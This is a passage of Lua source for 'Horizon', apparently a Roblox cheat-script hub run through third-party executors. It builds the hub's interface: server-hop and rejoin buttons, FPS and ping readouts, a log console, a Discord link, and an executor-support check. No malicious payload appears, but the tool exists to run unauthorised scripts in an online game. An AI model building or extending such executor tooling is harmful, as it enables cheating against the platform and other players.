FpsDisplay.Size = UDim2.new(0, 55, 1, 0)
FpsDisplay.Parent = StatsFrame

local PingDisplay = Instance.new("TextLabel")
PingDisplay.Font = Enum.Font.GothamBold
PingDisplay.TextSize = 11
PingDisplay.TextXAlignment = Enum.TextXAlignment.Right
PingDisplay.BackgroundTransparency = 1
PingDisplay.Size = UDim2.new(0, 60, 1, 0)
PingDisplay.Parent = StatsFrame

local ServerControlsFrame = Instance.new("Frame")
ServerControlsFrame.Name = "ServerControlsFrame"
ServerControlsFrame.Size = UDim2.new(0, 140, 0, 30)
ServerControlsFrame.Position = UDim2.new(1, -380, 0.5, -15)
ServerControlsFrame.BackgroundTransparency = 1
ServerControlsFrame.Visible = ClientConfig.ShowServerControls
ServerControlsFrame.Parent = TopBar

local ServerControlsLayout = Instance.new("UIListLayout")
ServerControlsLayout.FillDirection = Enum.FillDirection.Horizontal
ServerControlsLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
ServerControlsLayout.VerticalAlignment = Enum.VerticalAlignment.Center
ServerControlsLayout.Padding = UDim.new(0, 8)
ServerControlsLayout.Parent = ServerControlsFrame

local TopRejoinBtn = Instance.new("TextButton")
TopRejoinBtn.Size = UDim2.new(0, 65, 0, 24)
TopRejoinBtn.Text = "REJOIN"
TopRejoinBtn.Font = Enum.Font.GothamBold
TopRejoinBtn.TextSize = 10
TopRejoinBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
TopRejoinBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
TopRejoinBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopRejoinBtn).CornerRadius = UDim.new(0, 6)
ApplyHoverAnimation(TopRejoinBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36), TextColor3 = Color3.fromRGB(200, 200, 200)})

local TopHopBtn = Instance.new("TextButton")
TopHopBtn.Size = UDim2.new(0, 50, 0, 24)
TopHopBtn.Text = "HOP"
TopHopBtn.Font = Enum.Font.GothamBold
TopHopBtn.TextSize = 10
TopHopBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
TopHopBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
TopHopBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopHopBtn).CornerRadius = UDim.new(0, 6)

local TopDiscordBtn = Instance.new("TextButton")
TopDiscordBtn.Size = UDim2.new(0, 58, 0, 24)
TopDiscordBtn.Text = "DISCORD"
TopDiscordBtn.Font = Enum.Font.GothamBold
TopDiscordBtn.TextSize = 9
TopDiscordBtn.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
TopDiscordBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
TopDiscordBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopDiscordBtn).CornerRadius = UDim.new(0, 6)
TopDiscordBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	CopyDiscordInvite()
end)
ApplyHoverAnimation(TopHopBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36), TextColor3 = Color3.fromRGB(200, 200, 200)})

TopRejoinBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	TopRejoinBtn.Text = "..."
	local TeleportService = game:GetService("TeleportService")
	TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
end)

TopHopBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	if TopHopBtn:GetAttribute("Busy") then return end
	TopHopBtn:SetAttribute("Busy", true)
	TopHopBtn.Text = "..."
	task.spawn(function()
		local success, result = pcall(function()
			local url = "https://games.roblox.com/v1/games/" .. game.PlaceId .. "/servers/Public?sortOrder=Asc&limit=25"
			local response = game:HttpGet(url)
			local data = HttpService:JSONDecode(response)
			if data and data.data then
				for _, server in ipairs(data.data) do
					if server.playing < server.maxPlayers and server.id ~= game.JobId then
						game:GetService("TeleportService"):TeleportToPlaceInstance(game.PlaceId, server.id, LocalPlayer)
						return true
					end
				end
			end
			return false
		end)
		
		if not success or result == false then
			TopHopBtn.Text = "FAIL"
			SendNotificationToast("Server hop failed (slow wifi or no servers)", "error")
			task.wait(2)
		end
		if TopHopBtn and TopHopBtn.Parent then
			TopHopBtn.Text = "HOP"
			TopHopBtn:SetAttribute("Busy", false)
		end
	end)
end)

task.spawn(function()
	local lastUpdate = os.clock()
	local frames = 0
	RunService.RenderStepped:Connect(function()
		frames = frames + 1
	end)
	while true do
		task.wait(1)
		local activeTheme = Themes[CurrentTheme]
		local textCol = activeTheme and activeTheme.Text or Color3.fromRGB(245, 245, 245)
		FpsDisplay.TextColor3 = textCol
		PingDisplay.TextColor3 = textCol
		FpsDisplay.Text = "FPS: " .. tostring(frames)
		frames = 0
		local ping = 0
		pcall(function() ping = math.floor(LocalPlayer:GetNetworkPing() * 1000) end)
		if ping <= 0 then
			pcall(function()
				local pingString = Stats.Network.ServerStatsItem["Data Ping"]:GetValueString()
				local pingNum = string.match(pingString, "%d+")
				if pingNum then ping = tonumber(pingNum) end
			end)
		end
		PingDisplay.Text = "PING: " .. tostring(ping) .. "ms"
	end
end)

local WindowControls = Instance.new("Frame")
WindowControls.Name = "WindowControls"
WindowControls.Size = UDim2.new(0, 80, 0, 30)
WindowControls.Position = UDim2.new(1, -104, 0.5, -15)
WindowControls.BackgroundTransparency = 1
WindowControls.Parent = TopBar

local MinimizeButton = Instance.new("TextButton")
MinimizeButton.Name = "MinBtn"
MinimizeButton.Text = "—"
MinimizeButton.Size = UDim2.new(0, 30, 0, 30)
MinimizeButton.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
MinimizeButton.TextColor3 = Color3.fromRGB(200, 200, 200)
MinimizeButton.Font = Enum.Font.GothamBold
MinimizeButton.TextSize = 12
MinimizeButton.Parent = WindowControls
Instance.new("UICorner", MinimizeButton).CornerRadius = UDim.new(0, 8)
ApplyHoverAnimation(MinimizeButton, {BackgroundColor3 = Color3.fromRGB(45, 45, 45), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 35, 35), TextColor3 = Color3.fromRGB(200, 200, 200)})

local CloseButton = Instance.new("TextButton")
CloseButton.Name = "CloseBtn"
CloseButton.Text = "X"
CloseButton.Size = UDim2.new(0, 30, 0, 30)
CloseButton.Position = UDim2.new(1, -30, 0, 0)
CloseButton.BackgroundColor3 = Color3.fromRGB(192, 57, 43)
CloseButton.TextColor3 = Color3.fromRGB(255, 255, 255)
CloseButton.Font = Enum.Font.GothamBold
CloseButton.TextSize = 11
CloseButton.Parent = WindowControls
Instance.new("UICorner", CloseButton).CornerRadius = UDim.new(0, 8)
ApplyHoverAnimation(CloseButton, {BackgroundColor3 = Color3.fromRGB(231, 76, 60)}, {BackgroundColor3 = Color3.fromRGB(192, 57, 43)})

local Sidebar = Instance.new("Frame")
Sidebar.Name = "Sidebar"
Sidebar.Size = UDim2.new(0, 215, 1, -65)
Sidebar.Position = UDim2.new(0, 0, 0, 65)
Sidebar.BorderSizePixel = 0
Sidebar.Parent = FrameContainer

local SidebarCorner = Instance.new("UICorner")
SidebarCorner.CornerRadius = UDim.new(0, 14) 
SidebarCorner.Parent = Sidebar

Sidebar.ClipsDescendants = true

local SidebarLayout = Instance.new("UIListLayout")
SidebarLayout.Padding = UDim.new(0, 3)
SidebarLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
SidebarLayout.SortOrder = Enum.SortOrder.LayoutOrder
SidebarLayout.Parent = Sidebar

local SidebarPadding = Instance.new("UIPadding")
SidebarPadding.PaddingTop = UDim.new(0, 10)
SidebarPadding.PaddingLeft = UDim.new(0, 12)
SidebarPadding.PaddingRight = UDim.new(0, 12)
SidebarPadding.Parent = Sidebar

local Categories = {"Home", "Universal", "Games", "Visuals", "Legit", "Favorites", "Executor", "Servers", "Updates", "Feedback", "Settings"}
local HUB_VERSION = "v2.6.0"
local ExecutorTabs = {{Name = "Tab 1", Code = ""}}
local CurrentExecutorTab = 1
local PendingFeedbackPrefill = nil
local PendingFeedbackType = nil
for i, catName in ipairs(Categories) do
	local CatBtn = Instance.new("TextButton")
	CatBtn.Name = catName
	CatBtn.Text = "  " .. catName
	CatBtn.Size = UDim2.new(1, 0, 0, 36)
	CatBtn.Font = Enum.Font.GothamSemibold
	CatBtn.TextSize = 13
	CatBtn.TextColor3 = Color3.fromRGB(140, 145, 140)
	CatBtn.BackgroundTransparency = 1
	CatBtn.BackgroundColor3 = Color3.fromRGB(22, 24, 25)
	CatBtn.TextXAlignment = Enum.TextXAlignment.Left
	CatBtn.LayoutOrder = i
	CatBtn.Parent = Sidebar
	Instance.new("UICorner", CatBtn).CornerRadius = UDim.new(0, 8)

	local SelectionBar = Instance.new("Frame")
	SelectionBar.Name = "SelectionBar"
	SelectionBar.Size = UDim2.new(0, 4, 0, 18)
	SelectionBar.Position = UDim2.new(0, 0, 0.5, -9)
	SelectionBar.BackgroundColor3 = Color3.fromRGB(46, 204, 113)
	SelectionBar.BorderSizePixel = 0
	SelectionBar.Visible = (catName == "Home")
	SelectionBar.Parent = CatBtn
	Instance.new("UICorner", SelectionBar).CornerRadius = UDim.new(0, 2)

	CatBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		CurrentCategory = catName
		ApplyColorThemeScheme()
		RenderScriptsViewEngine(SearchBox.Text)
	end)

	ApplyHoverAnimation(CatBtn, {BackgroundTransparency = 0.7}, {BackgroundTransparency = 1})
end

local ContentContainer = Instance.new("ScrollingFrame")
ContentContainer.Name = "ContentContainer"
ContentContainer.Size = UDim2.new(1, -235, 1, -215)
ContentContainer.Position = UDim2.new(0, 225, 0, 75)
ContentContainer.BackgroundTransparency = 1
ContentContainer.BorderSizePixel = 0
ContentContainer.ScrollBarThickness = IsMobileDevice and 8 or 4
ContentContainer.ScrollingDirection = Enum.ScrollingDirection.Y
ContentContainer.ElasticBehavior = Enum.ElasticBehavior.Always
ContentContainer.ScrollBarImageColor3 = Color3.fromRGB(45, 45, 45)
ContentContainer.Parent = FrameContainer

local GridLayout = Instance.new("UIGridLayout")
if IsMobileDevice then
	GridLayout.CellSize = UDim2.new(0, 240, 0, 200)
	GridLayout.CellPadding = UDim2.new(0, 10, 0, 10)
else
	GridLayout.CellSize = UDim2.new(0, 275, 0, 210)
	GridLayout.CellPadding = UDim2.new(0, 16, 0, 16)
end
GridLayout.Parent = ContentContainer

local EmptyNoticeLabel = Instance.new("TextLabel")
EmptyNoticeLabel.Name = "EmptyNotice"
EmptyNoticeLabel.Text = "No scripts found."
EmptyNoticeLabel.Size = UDim2.new(1, -20, 0, 40)
EmptyNoticeLabel.Position = UDim2.new(0, 0, 0, 40)
EmptyNoticeLabel.Font = Enum.Font.GothamSemibold
EmptyNoticeLabel.TextSize = 30
EmptyNoticeLabel.BackgroundTransparency = 1
EmptyNoticeLabel.Visible = false
EmptyNoticeLabel.Parent = ContentContainer

local ConsoleFrame = Instance.new("Frame")
ConsoleFrame.Name = "ConsoleFrame"
ConsoleFrame.Size = UDim2.new(1, -235, 0, 115)
ConsoleFrame.Position = UDim2.new(0, 225, 1, -130)
ConsoleFrame.BorderSizePixel = 0
ConsoleFrame.Parent = FrameContainer
Instance.new("UICorner", ConsoleFrame).CornerRadius = UDim.new(0, 10)

local ConsoleHeader = Instance.new("TextLabel")
ConsoleHeader.Text = "  LOGS"
ConsoleHeader.Size = UDim2.new(1, 0, 0, 24)
ConsoleHeader.Font = Enum.Font.GothamBold
ConsoleHeader.TextSize = 10
ConsoleHeader.TextColor3 = Color3.fromRGB(90, 95, 91)
ConsoleHeader.TextXAlignment = Enum.TextXAlignment.Left
ConsoleHeader.Parent = ConsoleFrame
Instance.new("UICorner", ConsoleHeader).CornerRadius = UDim.new(0, 10)

local CopyConsoleBtn = Instance.new("TextButton")
CopyConsoleBtn.Text = "Copy Logs"
CopyConsoleBtn.Size = UDim2.new(0, 80, 0, 18)
CopyConsoleBtn.Position = UDim2.new(1, -175, 0, 3)
CopyConsoleBtn.Font = Enum.Font.GothamBold
CopyConsoleBtn.TextSize = 10
CopyConsoleBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
CopyConsoleBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
CopyConsoleBtn.Parent = ConsoleHeader
Instance.new("UICorner", CopyConsoleBtn).CornerRadius = UDim.new(0, 4)
ApplyHoverAnimation(CopyConsoleBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36)})

local ClearConsoleBtn = Instance.new("TextButton")
ClearConsoleBtn.Text = "Clear Logs"
ClearConsoleBtn.Size = UDim2.new(0, 80, 0, 18)
ClearConsoleBtn.Position = UDim2.new(1, -90, 0, 3)
ClearConsoleBtn.Font = Enum.Font.GothamBold
ClearConsoleBtn.TextSize = 10
ClearConsoleBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
ClearConsoleBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
ClearConsoleBtn.Parent = ConsoleHeader
Instance.new("UICorner", ClearConsoleBtn).CornerRadius = UDim.new(0, 4)
ApplyHoverAnimation(ClearConsoleBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36)})

local ConsoleScroll = Instance.new("ScrollingFrame")
ConsoleScroll.Size = UDim2.new(1, -16, 1, -32)
ConsoleScroll.Position = UDim2.new(0, 8, 0, 28)
ConsoleScroll.BackgroundTransparency = 1
ConsoleScroll.BorderSizePixel = 0
ConsoleScroll.ScrollBarThickness = 3
ConsoleScroll.ScrollBarImageColor3 = Color3.fromRGB(50, 50, 50)
ConsoleScroll.Parent = ConsoleFrame

local ConsoleLayout = Instance.new("UIListLayout")
ConsoleLayout.Padding = UDim.new(0, 4)
ConsoleLayout.SortOrder = Enum.SortOrder.LayoutOrder
ConsoleLayout.Parent = ConsoleScroll

function CopyDiscordInvite()
	local opened = false
	-- Try open in browser (executor / platform dependent)
	pcall(function()
		local GuiService = game:GetService("GuiService")
		if GuiService.OpenBrowserWindow then
			GuiService:OpenBrowserWindow(DISCORD_INVITE)
			opened = true
		end
	end)
	if not opened then
		pcall(function()
			if openbrowser then openbrowser(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if open_browser then open_browser(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if syn and syn.open_url then syn.open_url(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if fluxus and fluxus.open_url then fluxus.open_url(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if request then
				-- some mobile executors
				if setclipboard then setclipboard(DISCORD_INVITE) end
			end
		end)
	end

	if opened then
		pcall(function()
			SendNotificationToast("Opening Discord invite...", "success")
		end)
		return
	end

	-- Fallback: copy link
	local copied = false
	if setclipboard then
		copied = pcall(setclipboard, DISCORD_INVITE)
	end
	if not copied then
		pcall(function()
			if toclipboard then toclipboard(DISCORD_INVITE) copied = true end
		end)
	end
	pcall(function()
		if copied then
			SendNotificationToast("Couldn't open browser — Discord link copied!", "info")
		else
			SendNotificationToast("Discord: " .. DISCORD_INVITE, "info")
		end
	end)
end

local function LogToConsole(message, messageType)
	local msgStr = tostring(message or "")
	-- Dedupe: if the same message body already exists, keep only one and bump count
	for _, child in ipairs(ConsoleScroll:GetChildren()) do
		if child:IsA("TextLabel") and child:GetAttribute("RawMsg") == msgStr then
			local count = (child:GetAttribute("RepeatCount") or 1) + 1
			child:SetAttribute("RepeatCount", count)
			local timestamp = os.date("%H:%M:%S")
			if count > 1 then
				child.Text = string.format("[%s] %s  (x%d)", timestamp, msgStr, count)
			else
				child.Text = string.format("[%s] %s", timestamp, msgStr)
			end
			return
		end
	end

	local existingLogs = {}
	for _, child in ipairs(ConsoleScroll:GetChildren()) do
		if child:IsA("TextLabel") then table.insert(existingLogs, child) end
	end

	if #existingLogs >= 50 then
		table.sort(existingLogs, function(a, b) return a.LayoutOrder < b.LayoutOrder end)
		while #existingLogs >= 50 do
			local oldLog = table.remove(existingLogs, 1)
			if oldLog then oldLog:Destroy() end
		end
	end

	local LogLabel = Instance.new("TextLabel")
	LogLabel.Size = UDim2.new(1, 0, 0, 0)
	LogLabel.Font = Enum.Font.Code
	LogLabel.TextSize = 11
	LogLabel.TextXAlignment = Enum.TextXAlignment.Left
	LogLabel.BackgroundTransparency = 1
	LogLabel.TextWrapped = true
	LogLabel.LayoutOrder = os.time() + math.random(1, 1000)
	LogLabel.TextTransparency = 1
	LogLabel:SetAttribute("RawMsg", msgStr)
	LogLabel:SetAttribute("RepeatCount", 1)

	local timestamp = os.date("%H:%M:%S")
	LogLabel.Text = string.format("[%s] %s", timestamp, msgStr)

	if messageType == Enum.MessageType.MessageError then
		LogLabel.TextColor3 = Color3.fromRGB(231, 76, 60)
	elseif messageType == Enum.MessageType.MessageWarning then
		LogLabel.TextColor3 = Color3.fromRGB(241, 196, 15)
	else
		LogLabel.TextColor3 = Color3.fromRGB(180, 185, 180)
	end

	LogLabel.Parent = ConsoleScroll
	TweenService:Create(LogLabel, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Size = UDim2.new(1, 0, 0, 16), TextTransparency = 0}):Play()
	ConsoleScroll.CanvasSize = UDim2.new(0, 0, 0, ConsoleLayout.AbsoluteContentSize.Y + 16)
	ConsoleScroll.CanvasPosition = Vector2.new(0, ConsoleScroll.CanvasSize.Y.Offset)
end

LogService.MessageOut:Connect(LogToConsole)

ClearConsoleBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	for _, logObj in ipairs(ConsoleScroll:GetChildren()) do
		if logObj:IsA("TextLabel") then logObj:Destroy() end
	end
	ConsoleScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
end)

CopyConsoleBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	local compiledText = ""
	for _, logObj in ipairs(ConsoleScroll:GetChildren()) do
		if logObj:IsA("TextLabel") then compiledText = compiledText .. logObj.Text .. "\n" end
	end
	if setclipboard then
		setclipboard(compiledText)
		SendNotificationToast("Logs copied to clipboard.", "success")
	else
		SendNotificationToast("Clipboard operations not supported.", "error")
	end
end)

local function ClearViewportFrameElements()
	for _, child in ipairs(ContentContainer:GetChildren()) do
		if not child:IsA("UIGridLayout") and child.Name ~= "EmptyNotice" then child:Destroy() end
	end
end

ApplyColorThemeScheme = function()
	local activeConfig = Themes[CurrentTheme]
	if not activeConfig then return end

	FrameContainer.BackgroundColor3 = activeConfig.Background
	FrameContainer.BackgroundTransparency = 0
	ConsoleFrame.BackgroundColor3 = activeConfig.Background
	ConsoleFrame.BackgroundTransparency = 0
	Sidebar.BackgroundColor3 = activeConfig.Sidebar
	Sidebar.BackgroundTransparency = 0
	ConsoleHeader.BackgroundColor3 = activeConfig.Sidebar
	ConsoleHeader.BackgroundTransparency = 0

	local accentColor = GetAccentColor()
	TitleLabel.TextColor3 = accentColor
	EmptyNoticeLabel.TextColor3 = activeConfig.MutedText

	if FrameContainer:FindFirstChild("MainFrameStroke") then
		FrameContainer.MainFrameStroke.Color = activeConfig.IsRainbow and RainbowColor or activeConfig.Stroke
	end

	for _, childBtn in ipairs(Sidebar:GetChildren()) do
		if childBtn:IsA("TextButton") then
			if childBtn.Name == CurrentCategory then
				TweenService:Create(childBtn, TweenInfo.new(0.25, Enum.EasingStyle.Quad), {BackgroundColor3 = activeConfig.Card, TextColor3 = activeConfig.Text, BackgroundTransparency = 0}):Play()
				if childBtn:FindFirstChild("SelectionBar") then 
					childBtn.SelectionBar.Visible = true 
					TweenService:Create(childBtn.SelectionBar, TweenInfo.new(0.25), {BackgroundColor3 = accentColor, Size = UDim2.new(0, 4, 0, 18)}):Play()
				end
			else
				TweenService:Create(childBtn, TweenInfo.new(0.25, Enum.EasingStyle.Quad), {TextColor3 = activeConfig.MutedText, BackgroundTransparency = 1, BackgroundColor3 = activeConfig.Card}):Play()
				if childBtn:FindFirstChild("SelectionBar") then childBtn.SelectionBar.Visible = false end
			end
		end
	end
end

local function AnimateCardEntrance(cardFrame)
	cardFrame.BackgroundTransparency = 0.4
	TweenService:Create(cardFrame, TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
		BackgroundTransparency = 0
	}):Play()
end

RenderScriptsViewEngine = function(searchFilter)
	ClearViewportFrameElements()
	local activeTheme = Themes[CurrentTheme]

	if CurrentCategory == "Home" then
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local UserCard = Instance.new("Frame")
		UserCard.BackgroundColor3 = activeTheme.Card
		UserCard.BorderSizePixel = 0
		UserCard.Parent = ContentContainer
		Instance.new("UICorner", UserCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(UserCard)

		local AvatarImage = Instance.new("ImageLabel")
		AvatarImage.Name = "UserAvatar"
		AvatarImage.Size = UDim2.new(0, 64, 0, 64)
		AvatarImage.Position = UDim2.new(0, 16, 0, 16)
		AvatarImage.BackgroundTransparency = 1
		AvatarImage.Image = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. LocalPlayer.UserId .. "&width=150&height=150&format=png"
		AvatarImage.Parent = UserCard
		Instance.new("UICorner", AvatarImage).CornerRadius = UDim.new(0, 32)

		local WelcomeBackText = Instance.new("TextLabel")
		WelcomeBackText.Text = "WELCOME BACK,"
		WelcomeBackText.Size = UDim2.new(1, -100, 0, 14)
		WelcomeBackText.Position = UDim2.new(0, 94, 0, 24)
		WelcomeBackText.Font = Enum.Font.GothamBold
		WelcomeBackText.TextSize = 10
		WelcomeBackText.TextColor3 = activeTheme.MutedText
		WelcomeBackText.TextXAlignment = Enum.TextXAlignment.Left
		WelcomeBackText.BackgroundTransparency = 1
		WelcomeBackText.Parent = UserCard

		local ProfileNameText = Instance.new("TextLabel")
		ProfileNameText.Text = LocalPlayer.DisplayName
		ProfileNameText.Size = UDim2.new(1, -100, 0, 22)
		ProfileNameText.Position = UDim2.new(0, 94, 0, 38)
		ProfileNameText.Font = Enum.Font.GothamBold
		ProfileNameText.TextSize = 16
		ProfileNameText.TextColor3 = activeTheme.Text
		ProfileNameText.TextXAlignment = Enum.TextXAlignment.Left
		ProfileNameText.BackgroundTransparency = 1
		ProfileNameText.Parent = UserCard

		local WelcomeDesc = Instance.new("TextLabel")
		WelcomeDesc.Text = "Welcome to Horizon! I hope you are having fun!"
		WelcomeDesc.Size = UDim2.new(1, -32, 0, 75)
		WelcomeDesc.Position = UDim2.new(0, 16, 0, 95)
		WelcomeDesc.Font = Enum.Font.GothamSemibold
		WelcomeDesc.TextSize = 11
		WelcomeDesc.TextColor3 = activeTheme.MutedText
		WelcomeDesc.TextWrapped = true
		WelcomeDesc.TextXAlignment = Enum.TextXAlignment.Left
		WelcomeDesc.TextYAlignment = Enum.TextYAlignment.Top
		WelcomeDesc.BackgroundTransparency = 1
		WelcomeDesc.Parent = UserCard

		local SupportCard = Instance.new("Frame")
		SupportCard.BackgroundColor3 = activeTheme.Card
		SupportCard.BorderSizePixel = 0
		SupportCard.Parent = ContentContainer
		Instance.new("UICorner", SupportCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(SupportCard)

		local SupportTitle = Instance.new("TextLabel")
		SupportTitle.Text = "EXECUTOR STATUS"
		SupportTitle.Size = UDim2.new(1, -32, 0, 20)
		SupportTitle.Position = UDim2.new(0, 16, 0, 14)
		SupportTitle.Font = Enum.Font.GothamBold
		SupportTitle.TextSize = 10
		SupportTitle.TextColor3 = activeTheme.MutedText
		SupportTitle.TextXAlignment = Enum.TextXAlignment.Left
		SupportTitle.BackgroundTransparency = 1
		SupportTitle.Parent = SupportCard

		local ExecName = (identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown Executor"
		local ExecLabel = Instance.new("TextLabel")
		ExecLabel.Text = ExecName:upper()
		ExecLabel.Size = UDim2.new(1, -32, 0, 22)
		ExecLabel.Position = UDim2.new(0, 16, 0, 36)
		ExecLabel.Font = Enum.Font.GothamBold
		ExecLabel.TextSize = 14
		ExecLabel.TextColor3 = activeTheme.Text
		ExecLabel.TextXAlignment = Enum.TextXAlignment.Left
		ExecLabel.BackgroundTransparency = 1
		ExecLabel.Parent = SupportCard

		local HasFileIO = (readfile and writefile) and true or false
		local ExecutionSupported = (loadstring ~= nil and HasFileIO)

		local SupportBadge = Instance.new("TextLabel")
		SupportBadge.Size = UDim2.new(1, -32, 0, 26)
		SupportBadge.Position = UDim2.new(0, 16, 0, 68)
		SupportBadge.Font = Enum.Font.GothamBold
		SupportBadge.TextSize = 10
		SupportBadge.TextColor3 = ExecutionSupported and Color3.fromRGB(46, 204, 113) or Color3.fromRGB(241, 196, 15)
		SupportBadge.BackgroundColor3 = activeTheme.Background
		SupportBadge.Text = ExecutionSupported and "🟢 FULL SUPPORT" or "🟡 PARTIAL SUPPORT"
		SupportBadge.Parent = SupportCard
		Instance.new("UICorner", SupportBadge).CornerRadius = UDim.new(0, 6)

		local SystemStatusDesc = Instance.new("TextLabel")
		SystemStatusDesc.Text = "Your executor is fully supported."
		SystemStatusDesc.Size = UDim2.new(1, -32, 0, 110)
		SystemStatusDesc.Position = UDim2.new(0, 16, 0, 110)
		SystemStatusDesc.Font = Enum.Font.GothamSemibold
		SystemStatusDesc.TextSize = 11
		SystemStatusDesc.TextColor3 = activeTheme.MutedText
		SystemStatusDesc.TextWrapped = true
		SystemStatusDesc.TextXAlignment = Enum.TextXAlignment.Left
		SystemStatusDesc.TextYAlignment = Enum.TextYAlignment.Top
		SystemStatusDesc.BackgroundTransparency = 1
		SystemStatusDesc.Parent = SupportCard

		local DiscordCard = Instance.new("Frame")
		DiscordCard.BackgroundColor3 = activeTheme.Card
		DiscordCard.BorderSizePixel = 0
		DiscordCard.Parent = ContentContainer
		Instance.new("UICorner", DiscordCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(DiscordCard)

		local DiscordTitle = Instance.new("TextLabel")
		DiscordTitle.Text = "DISCORD SERVER"
		DiscordTitle.Size = UDim2.new(1, -32, 0, 20)
		DiscordTitle.Position = UDim2.new(0, 16, 0, 14)
		DiscordTitle.Font = Enum.Font.GothamBold
		DiscordTitle.TextSize = 10
		DiscordTitle.TextColor3 = activeTheme.MutedText
		DiscordTitle.TextXAlignment = Enum.TextXAlignment.Left
		DiscordTitle.BackgroundTransparency = 1
		DiscordTitle.Parent = DiscordCard

		local DiscordDesc = Instance.new("TextLabel")
		DiscordDesc.Text = "Join the Horizon community for updates, help, and scripts."
		DiscordDesc.Size = UDim2.new(1, -32, 0, 40)
		DiscordDesc.Position = UDim2.new(0, 16, 0, 40)
		DiscordDesc.Font = Enum.Font.GothamSemibold
		DiscordDesc.TextSize = 12
		DiscordDesc.TextColor3 = activeTheme.Text
		DiscordDesc.TextWrapped = true
		DiscordDesc.TextXAlignment = Enum.TextXAlignment.Left
		DiscordDesc.BackgroundTransparency = 1
		DiscordDesc.Parent = DiscordCard

		local DiscordBtn = Instance.new("TextButton")
		DiscordBtn.Size = UDim2.new(1, -32, 0, 36)
		DiscordBtn.Position = UDim2.new(0, 16, 1, -52)
		DiscordBtn.Text = "JOIN DISCORD"
		DiscordBtn.Font = Enum.Font.GothamBold
		DiscordBtn.TextSize = 13
		DiscordBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		DiscordBtn.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
		DiscordBtn.Parent = DiscordCard
		Instance.new("UICorner", DiscordBtn).CornerRadius = UDim.new(0, 8)
		DiscordBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			CopyDiscordInvite()
		end)
		
		local ExecutedCard = Instance.new("Frame")
		ExecutedCard.BackgroundColor3 = activeTheme.Card
		ExecutedCard.BorderSizePixel = 0
		ExecutedCard.Parent = ContentContainer
		Instance.new("UICorner", ExecutedCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ExecutedCard)

		local ExecutedTitle = Instance.new("TextLabel")
		ExecutedTitle.Text = "TOTAL SCRIPTS EXECUTED"
		ExecutedTitle.Size = UDim2.new(1, -32, 0, 20)
		ExecutedTitle.Position = UDim2.new(0, 16, 0, 14)
		ExecutedTitle.Font = Enum.Font.GothamBold
		ExecutedTitle.TextSize = 10
		ExecutedTitle.TextColor3 = activeTheme.MutedText
		ExecutedTitle.TextXAlignment = Enum.TextXAlignment.Left
		ExecutedTitle.BackgroundTransparency = 1
		ExecutedTitle.Parent = ExecutedCard

		local CounterLabel = Instance.new("TextLabel")
		CounterLabel.Text = tostring(ClientConfig.ScriptsExecutedCount)
		CounterLabel.Size = UDim2.new(1, -32, 0, 70)
		CounterLabel.Position = UDim2.new(0, 16, 0, 40)
		CounterLabel.Font = Enum.Font.GothamBold
		CounterLabel.TextSize = 58
		CounterLabel.TextColor3 = GetAccentColor()
		CounterLabel.TextXAlignment = Enum.TextXAlignment.Left
		CounterLabel.BackgroundTransparency = 1
		CounterLabel.Parent = ExecutedCard

		local ExecutedDesc = Instance.new("TextLabel")
		ExecutedDesc.Text = "Counts the amount of scripts you have successfuly executed with Horizon."
		ExecutedDesc.Size = UDim2.new(1, -32, 0, 50)
